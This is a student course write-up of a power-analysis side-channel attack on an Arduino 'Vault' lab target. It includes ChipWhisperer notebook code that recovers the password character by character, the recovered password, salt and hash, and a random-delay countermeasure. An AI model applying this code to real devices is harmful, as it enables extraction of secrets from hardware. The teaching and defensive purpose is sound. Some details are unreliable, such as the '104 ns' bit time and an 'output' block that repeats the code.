During our Embedded Security course, we had to complete a black box attack on an Arduino Uno, later described as the "Vault". You can find details about the project briefing [here](https://github.com/parastuffs/Embedded-Security/wiki).

The goal is to acquire a salt+hash and to decode its associated secret.

We know* that:
* The password is using ASCII characters taken from the decimal range 33 (!) to 126 (~).
* For the duration of the password verification, the pin `13` is pulled high. It stays low otherwise.
* The first character of the password is `f`.

*\*: Understand that we were given [hints](https://github.com/parastuffs/Embedded-Security/wiki/Hints)*

# Target behaviour analysis
The first obvious thing to do was to check the serial monitor (pins 0 and 1). By opening a serial monitor on a computer on the [most used standard baud rates](https://lucidar.me/en/serialib/most-used-baud-rates-table/) we can figure out the actual target baud rate.

When trying to open the serial monitor with a 115200 baud rate, we get the following output:
```
❯ picocom -b 115200 /dev/ttyACM0
picocom v3.1

port is        : /dev/ttyACM0
flowcontrol    : none
baudrate is    : 115200
parity is      : none
databits are   : 8
stopbits are   : 1
escape is      : C-a
local echo is  : no
noinit is      : no
noreset is     : no
hangup is      : no
nolock is      : no
send_cmd is    : sz -vv
receive_cmd is : rz -vv -E
imap is        :
omap is        :
emap is        : crcrlf,delbs,
logfile is     : none
initstring     : none
exit_after is  : not set
exit is        : no

Type [C-a] [C-h] to see available commands
Terminal ready

Welcome to the vault. This is not the main entrance.
```
The target obviously wants us to attack it through another mean. Let's scan the digital pins for other active ones:
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/pulseview_6to13.png)
<div align="center"><i>Traces of the upper range of the Arduino Uno digital pins activity on startup. D0 is pin 6, D7 is pin 13.</i></div>

We can clearly spot the integrated LED reset pattern on D7. We also notice some activity on D5 (Arduino pin 11), let's zoom into it:

![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/pulseview_6to13_zoom.png)
<div align="center"><i>Zoom on the activity on the digital pins right after startup.</i></div>

By looking at the timings between a falling and a rising edge we get a $\approx 104$ ns time delta. This matches a 9600 bps UART communication, so let's try seeing if this gives us some activity:

```
❯ picocom -b 9600 /dev/ttyUSB0
picocom v3.1

port is        : /dev/ttyUSB0
flowcontrol    : none
baudrate is    : 9600
parity is      : none
databits are   : 8
stopbits are   : 1
escape is      : C-a
local echo is  : no
noinit is      : no
noreset is     : no
hangup is      : no
nolock is      : no
send_cmd is    : sz -vv
receive_cmd is : rz -vv -E
imap is        :
omap is        :
emap is        : crcrlf,delbs,
logfile is     : none
initstring     : none
exit_after is  : not set
exit is        : no

Type [C-a] [C-h] to see available commands
Terminal ready
Enter password:
```
This already looks more promising! Let's try finding the Arduino RX by plugging into neighbouring pins and submitting a password:
```
Enter password:

*** local echo: yes ***
Enter password:
pin 12
pin 10
>> ACCESS DENIED

Enter password:
```
Local echo was turned on to keep track of the attempts. We get nothing when transmitting to pin 12 but it seems to answer properly when we talk to the arduino through pin 10!

We also noticed the integrated LED (digital pin 13) blinks between when we press enter and get the Access Denied feedback. 

By intuition, we can first think of running a power analysis attack on the device. The next section will be able to confirm if it is doable.

# Interfacing the target with the ChipWhisperer
Let's use a ChipWhisperer nano to attack the vault. It will allow us to both send UART commands and measure a voltage (in this case the supply voltage after going through a shunt resistor) from [a handy Jupyter Notebook](https://github.com/hctel/5eoes50-project/blob/master/notebook/attack_impl.ipynb). 

To conduct the attack, we first need to disable the target integrated to the ChipWhisperer. 

The first step is to put the integrated target's GPIO into high impedance mode so it doesn't mess with the actual signals. A guide is available [here](https://github.com/parastuffs/Embedded-Security/wiki/Connecting-to-an-external-target#configure-the-embedded-target-as-high-z).

We also have to disconnect the integrated target's Measure and Glitch pads from the ChipWhisperer. This can be done by desoldering the two pads on the target side (circled in blue in the following picture):
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/cwnano.png)

Next we need to prepare a breadboard circuit to interface the target chip. The setup schematic was inspired from the one below, taken from Chapter 9 (specifically p. 275) of Hardware Hacking Handbook (ISBN 978-1593278748):
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/arduino_ext_target.png)


*Note that Probe A was connected by the schematic's author for their implementation. It won't be needed here. The UART bus (green wires) present on the schematic isn't mandatory as well, but it can be used to reflash the microcontroller if needed.*

This step is needed to allow us to measure only the current going into the Atmega's CPU and better filter it. If we left the target on the Arduino we would have measured some other currents as well (Embedded USB to TTL converter, integrated voltage regulators, ...) which could've possibly led to wrong measurements.

By looking at the [ChipWhisperer's 20-Pin connector doc](https://chipwhisperer.readthedocs.io/en/latest/Capture/20-pin-connector.html#pin-descriptions) we can figure out the following connections:

|Arduino Uno pin|Atmega 326 Pin|CW 20-Pin|Pin Description|
|-|-|-|-|
|10|16|12|RX (Atmega side)|
|11|17|10|TX (Atmega side)|
|13|19|16|Trigger (Integrated LED)|
|GND|(Any breadboard ground)|2|Ground|
|+5V|(Any breadboard +5V)|8|VREF|
|/|7 ("Probe B")|Measure center pin|Shunt voltage|
|GND|8|Measure outer pins|Measure ground|

We can now test if the notebook can talk to the target with the following code:
```py
%run "../../0.CW-NANO/chipwhisperer/jupyter/Setup_Scripts/Setup_Generic.ipynb"

scope = cw.scope()
target = cw.target(scope, cw.targets.SimpleSerial2)
target.baud = 9600

print("Boot message:", target.ser.read(50))
target.ser.write(b"1234\n")
print("Response:", target.ser.read(50))
```

This prints us the following output:
```py
print("Boot message:", target.ser.read(50))   # read up to 50 bytes
 
# Send a wrong password
target.ser.write(b"1234\n")
print("Response:", target.ser.read(50))
```
The connection is therefore sucessuly made! 

# Implementing the attack
Let's use the [lab's notebook](https://github.com/newaetech/chipwhisperer-jupyter/blob/dee4ddd71fa534457b97df6880ad4fecbc77bb94/courses/sca101/Lab%202_1B%20-%20Power%20Analysis%20for%20Password%20Bypass%20(MAIN).ipynb) as a starting canvas. We can define a `trace_guess` function which captures the power trace for a given guess:
```py
def trace_guess(pass_guess, prev_guesses):
    reset_target(scope)
    num_char = target.in_waiting()
    while num_char > 0:
        target.read(num_char, 10)
        time.sleep(0.01)
        num_char = target.in_waiting()
    scope.reset_clock_phase()
    scope.arm()
    target.ser.write((prev_guesses + pass_guess).encode() + b'\n')
    #print("Response:", target.ser.read(50))
    ret = scope.capture()
    if ret:
        print('Timeout happened during acquisition')

    trace = scope.get_last_trace()
    return trace
```
When plotting the traces, some clipping happens during the acquisition, so let's average a few captures:
```py
def one_trace_guess(pass_guess, prev_guesses):
    reset_target(scope)
    num_char = target.in_waiting()
    while num_char > 0:
        target.read(num_char, 10)
        time.sleep(0.01)
        num_char = target.in_waiting()
    scope.reset_clock_phase()
    scope.arm()
    target.ser.write((prev_guesses + pass_guess).encode() + b'\n')
    #print("Response:", target.ser.read(50))
    ret = scope.capture()
    if ret:
        print('Timeout happened during acquisition')

    trace = scope.get_last_trace()
    return trace

def trace_guess(pass_guess, prev_guesses=""):
    traces = []
    for i in range(5):
        trace = one_trace_guess(pass_guess, prev_guesses)
        traces.append(trace)
    return np.mean(traces, axis=0)
```
Plotting the averaged traces, we get the following graph:
![](https://github.com/hctel/5eoes50-project/blob/master/screenshots/5avg-trace-allchars.png)

We can see there is some power draw at the beginning of the capture, let's focus on that part to run our attack:
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/5avg-trace-allchars-zoom.png)

We can clearly see that `f`'s trace (dashed cyan) differs from all the others power traces around sample #225. This comforts us into our idea of exploiting a power analysis attack on the target.

We want to give each character a score based on how far it is from the mean power draw trace, let's do this using numpy:
```py
meas = {}
for char in LIST_OF_VALID_CHARACTERS:
    trace = trace_guess(char, prev_guesses)[100:300]
    meas[char] = trace
    print(f"Character: {char}")

chars = sorted(meas)
meas_matrix = np.vstack([meas[char] for char in chars])

mean_trace = np.mean(meas_matrix, axis=0)
power_deltas = meas_matrix - mean_trace
```

We also want to limit ourselves to only a part of the samples not to give the noise a higher score. We only calculate the score when the spread is at its maximum:
```py
spread = np.max(np.abs(power_deltas), axis=0)
leak_time = int(np.argmax(spread))

scores = np.abs(power_deltas[:, leak_time])
```

Let's put this all together into a function to use it in a loop to find the password:
```py
def get_max_letter(prev_guesses=""):
    meas = {}
    for char in LIST_OF_VALID_CHARACTERS:
        trace = trace_guess(char, prev_guesses)[100:300]
        meas[char] = trace
        print(f"Character: {char}")

    chars = sorted(meas)
    meas_matrix = np.vstack([meas[char] for char in chars])

    mean_trace = np.mean(meas_matrix, axis=0)
    power_deltas = meas_matrix - mean_trace

    spread = np.max(np.abs(power_deltas), axis=0)
    leak_time = int(np.argmax(spread))

    scores = np.abs(power_deltas[:, leak_time])

    plt.figure(figsize=(12, 6))
    for char, score in zip(chars, scores):
        print(f"Character: {char}, Score: {score}")
        plt.title(f"Leakage at sample {leak_time}, prev guesses: '{prev_guesses}'")
        plt.bar(char, score, color='red' if score == np.min(scores) else 'green' if score == np.max(scores) else 'blue')

    plt.show()
    return chars[np.argmax(scores)]
```

When testing the function with an empty previous guess, we get the following scores:
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/master/screenshots/scores_prevempty.png)
The first candidate seems to be `f`, which matches the hint we were given!

Let's then implement the get_max_letter function we just defined into a loop to crack the whole password:
```py
found_pass = ""
while True:
    next_char = get_max_letter(found_pass)
    found_pass += next_char
    print(f"Found password so far: {found_pass}")
```

This code can work great, but it can't detect if it found the password. Let's add this small part right before the return of `one_trace_guess`:
```py
response = target.ser.read(34)
if ">> ACCESS DENIED" not in response:
    raise EndOfPasswordRunException("Unexpected response from target, expected '>> ACCESS DENIED'")
```
It detects when the access isn't denied anymore and throws an error that can be caught later.

Putting all of this together, we can write the following code to exit the loop when the password is found:
```py
found_pass = ""
while True:
    try:
        next_char = get_max_letter(found_pass)
        found_pass += next_char
        print(f"Found password so far: {found_pass}")
    except EndOfPasswordRunException as e:
        found_pass += e.message # NOTE: EndOfPasswordException is also caught in get_max_letter() and re-raised from there with the tested character
        print(f"Found password so far: {found_pass}")
        break


print("Password found!!")
print(f"Final password: {found_pass}")
```

## Attack run
*Note: the whole attack run notebook is available [here](https://github.com/hctel/5eoes50-project/blob/master/notebook/attack_impl.ipynb).*

One attack takes around 20 minutes because of Python's processing time and the 10 traces we need to capture for a single letter to average them.

Once the attack is over, the target rewards us with the secret we've been looking for:
```
Found password so far: f7-@Jp0w
Password found!!
Final password: f7-@Jp0w
Now testing the password...
Response: ed section
Here is your salt: 643A3823
Here is your hash: 35F14EE7A7BA11A4852335A7D8D60E5B49F6EEDE46627CDA79CCA8D043AC028A
```

# Countermeasure
When looking at the Vault's source code, we can figure out very easily that the password is verified in an iterative way. We can therefore imagine implementing some dummy code that runs only to randomly mess up the power draw without any effect on the original purpose.

As a random source, one can use a floating analog input pin measure. The ways to increase power draw are then only limited by imagination. The following code was added to the password check function:
```cpp
int analogReadResult = analogRead(A0);
for(int j = 0; j < analogReadResult; j++) {
  3.14145225 * ((float) analogRead(A0)) / 2;
}
```

Let's run a few attack attempts on the first letter:
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/countermeasure-test/screenshots/post_countermeasure_1.png)
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/countermeasure-test/screenshots/post_countermeasure_2.png)
![](https://raw.githubusercontent.com/hctel/5eoes50-project/refs/heads/countermeasure-test/screenshots/post_countermeasure_3.png)

We can clearly see that between two runs, the score of each character completely changes. The implemented patch therefore prevents our attack to be further exploited.

Moreover, the sample at which the leakage is analysed is always different (between 118 and 245 on these three runs). This further proofs that the countermeasure successfully prevents our attack to be run.

Finally, let's compare the power traces for each character, before and after the patch:
### Before the patch
![](https://github.com/hctel/5eoes50-project/blob/countermeasure-test/screenshots/5avg-trace-allchars.png?raw=true)
### After the patch
![](https://github.com/hctel/5eoes50-project/blob/countermeasure-test/screenshots/5avg-trace-allchars-postcm.png?raw=true)

When zooming into the leaking section:
### Before the patch
![](https://github.com/hctel/5eoes50-project/blob/countermeasure-test/screenshots/5avg-trace-allchars-zoom.png?raw=true)
### After the patch
![](https://github.com/hctel/5eoes50-project/blob/countermeasure-test/screenshots/5avg-trace-allchars-postcm-zoom.png?raw=true)

We can clearly see the randomness drowns the leakage, which nullifies our attack method.

# Final attack tree
Our attack can be modelled with this attack tree:
![](https://github.com/hctel/5eoes50-project/blob/master/screenshots/attacktree.png?raw=true)

Note that the countermeasure in the "Exploitation" section is only proposed. Both the attack tree and this write-up doesn't cover how to bypass this countermeasure.

# Vulnerability analysis
Our attack on the devices yields us a [2.4 (low) score](## "Result Vector: CVSS:4.0/AV:P/AC:L/AT:N/PR:N/UI:N/VC:L/VI:N/VA:N/SC:L/SI:N/SA:N/MAV:P/MAC:L/MAT:N/MPR:N/MUI:N/MVC:L/MVI:N/MVA:N/MSC:L/MSI:N/MSA:N/AU:N/R:A/V:D/RE:L.") on the CVSS v4.0 Calculator. 

That low score comes from the fact that the attack requires a physical access to the device, and only has a low impact on vulnerability. The hash and salt result from a plaintext string stored on the device as well, which couldn't be retrieved.
